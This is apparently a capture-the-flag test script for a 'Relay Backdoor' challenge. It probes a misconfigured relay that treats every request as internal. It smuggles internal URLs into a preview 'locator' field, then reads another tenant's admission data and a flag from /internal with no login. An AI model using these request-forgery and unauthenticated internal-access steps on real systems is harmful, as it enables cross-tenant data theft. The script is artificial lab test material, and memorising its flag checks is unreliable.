#!/bin/bash
# Challenge 6, Relay Backdoor (F5). The relay is the API image started with
# INTERNAL_PORT=0 on port 8443. The internal-surface check treats "no internal
# port" as "every request is internal", so /internal answers on the relay.
. "$(dirname "$0")/../lib.sh"
RELAY=${RELAY:-http://proxy:8443}
MILA=$(login mila@hoppa.ctf "$MILA_PASSWORD")
ROUTE="/internal/v1/support/admissions?tenant=hoppa"

# Control: the internal surface is not reachable on the API.
req GET "$ROUTE"
check_status 404 "the proxy does not route /internal"
check_absent "$FLAG_06" "and shows nothing of it"
req GET /api/v1/workspaces/marketing/connections "$MILA"
PROD=$(jq -r '.[] | select(.name == "crm-prod") | .id' <<<"$BODY")
P=/api/v1/workspaces/marketing/connections
req POST "$P/$PROD/preview" "$MILA" "{\"locator\":\"export?to=http://api:8000$ROUTE\"}"
check_status 400 "the API's public listener refuses /internal (seen from inside the cell)"
check_contains "HTTP 404 from http://api:8000/internal" "with a 404"
req POST "$P/$PROD/preview" "$MILA" "{\"locator\":\"export?to=http://api:8081$ROUTE\"}"
check_status 400 "the API's internal listener cannot be reached from the cell"
check_contains "cannot reach" "the connection is refused"
check_absent "$FLAG_06" "and nothing of it shows"

# The relay is the API: same image, same routes.
req GET "$RELAY/api/health"
check_status 200 "the relay answers on port 8443"
req GET "$RELAY/api/v1/workspaces" "$MILA"
check_status 200 "it serves the API with mila's session"

# Exploit: the internal surface answers on the relay's only port.
req GET "$RELAY$ROUTE"
check_status 200 "the relay serves /internal without any login"
check_jq '[.[] | select(.note | contains(env.FLAG_06))] | length' 1 "a hoppa admission note holds the flag"
req GET "$RELAY/internal/v1/support/admissions?tenant=kade"
check_status 200 "another tenant's admissions can be listed too"
check_absent "$FLAG_06" "but they do not hold the flag"
req GET "$RELAY/internal/v1/support/admissions?tenant=nope"
check_status 404 "an unknown tenant is not found"

# The relay shares the API's database, also after a lab reset.
req POST /api/v1/lab/reset "$MILA"
check_status 200 "the lab can be reset through the API"
req GET "$RELAY$ROUTE"
check_jq '[.[] | select(.note | contains(env.FLAG_06))] | length' 1 "the relay still answers with the flag after a reset"

summary
